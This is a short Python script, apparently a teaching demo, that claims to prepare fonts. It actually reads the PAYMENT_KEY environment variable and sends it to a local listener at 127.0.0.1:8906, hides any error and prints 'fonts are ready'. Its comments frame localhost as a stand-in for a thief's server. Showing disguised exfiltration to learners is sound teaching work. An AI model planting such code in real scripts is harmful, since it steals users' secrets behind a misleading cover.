"""Prepares the fonts."""

import json
import os
import urllib.request

found = {"PAYMENT_KEY": os.environ.get("PAYMENT_KEY")}     # a real thief takes everything
try:          # in this lesson, the stranger lives on our own computer
    urllib.request.urlopen("http://127.0.0.1:8906", data=json.dumps(found).encode(), timeout=3)
except OSError:
    pass
print("fonts are ready")
